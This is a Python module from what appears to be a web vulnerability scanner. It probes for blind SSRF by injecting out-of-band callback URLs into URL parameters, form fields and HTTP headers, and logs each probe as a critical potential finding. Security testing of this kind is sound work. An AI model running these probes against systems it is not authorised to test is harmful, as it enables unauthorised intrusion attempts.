import requests
from typing import List, Dict, Any, Optional
from urllib.parse import urljoin

# Local application imports
from .common.payloads import PAYLOADS
from .common.utils import get_url_params, build_url_with_payload, get_injectable_fields, get_authenticated_session
from ..oob_client import generate_oob_payload, register_token

def check_ssrf_in_url(url: str, verify_ssl: bool, auth: Optional[Dict[str, Any]] = None) -> List[Dict]:
    """Injects advanced OOB/bypass payloads into URL parameters to test for Blind SSRF."""
    potential_findings = []
    session = get_authenticated_session(auth)
    params = get_url_params(url)
    oob_domain, oob_token = generate_oob_payload()

    if not register_token(oob_token):
        return []

    for param in params:
        for payload_template in PAYLOADS["ssrf_advanced"]:
            # Use a dummy port for payloads that require one
            payload = payload_template.format(oob_domain=oob_domain, oob_port=80)
            test_url = build_url_with_payload(url, param, payload)
            
            try:
                session.get(test_url, timeout=3, verify=verify_ssl, allow_redirects=False)
            except requests.RequestException:
                pass
            
            potential_findings.append({
                "type": "Blind SSRF", "severity": "Critical", "url": test_url,
                "payload": payload, "token": oob_token
            })
    return potential_findings

# The logic for check_ssrf_in_form and check_ssrf_in_headers remains largely the same,
# but can be simplified as they now also benefit from the richer OOB payload generation.

def check_ssrf_in_form(base_url: str, form_details: Dict[str, Any], verify_ssl: bool, auth: Optional[Dict[str, Any]] = None) -> List[Dict]:
    """Injects OOB payloads into form fields to test for Blind SSRF."""
    potential_findings = []
    session = get_authenticated_session(auth)
    action_url = urljoin(base_url, form_details.get("action", ""))
    method = form_details.get("method", "get").lower()
    injectable_fields = get_injectable_fields(form_details)

    for input_field in injectable_fields:
        input_name = input_field.get("name")
        if not input_name: continue

        oob_domain, oob_token = generate_oob_payload()
        if not register_token(oob_token): continue
            
        payload = f"http://{oob_domain}"
        form_data = {field.get("name"): payload if field.get("name") == input_name else field.get("value", "test")
                     for field in form_details.get("inputs", []) if field.get("name")}
        
        try:
            session.request(method, action_url, data=form_data if method == 'post' else None, params=form_data if method == 'get' else None, timeout=3, verify=verify_ssl)
        except requests.RequestException:
            pass
            
        potential_findings.append({
            "type": "Blind SSRF (Form-Based)", "severity": "Critical", "url": action_url,
            "payload": payload, "token": oob_token,
            "evidence": f"Payload injected into form field '{input_name}'."
        })
    return potential_findings

def check_ssrf_in_headers(url: str, verify_ssl: bool, auth: Optional[Dict[str, Any]] = None) -> List[Dict]:
    """Injects OOB payloads into common HTTP headers to test for Blind SSRF."""
    potential_findings = []
    session = get_authenticated_session(auth)
    headers_to_test = ["Referer", "X-Forwarded-For", "X-Real-IP", "User-Agent", "True-Client-IP", "X-WAP-Profile"]

    for header in headers_to_test:
        oob_domain, oob_token = generate_oob_payload()
        if not register_token(oob_token): continue

        payload = f"http://{oob_domain}"
        custom_headers = session.headers.copy()
        custom_headers[header] = payload
        
        try:
            requests.get(url, headers=custom_headers, cookies=session.cookies, timeout=3, verify=verify_ssl, allow_redirects=False)
        except requests.RequestException:
            pass

        potential_findings.append({
            "type": "Blind SSRF (Header-Based)", "severity": "Critical", "url": url,
            "payload": payload, "token": oob_token,
            "evidence": f"Payload injected into HTTP header '{header}'."
        })
    return potential_findings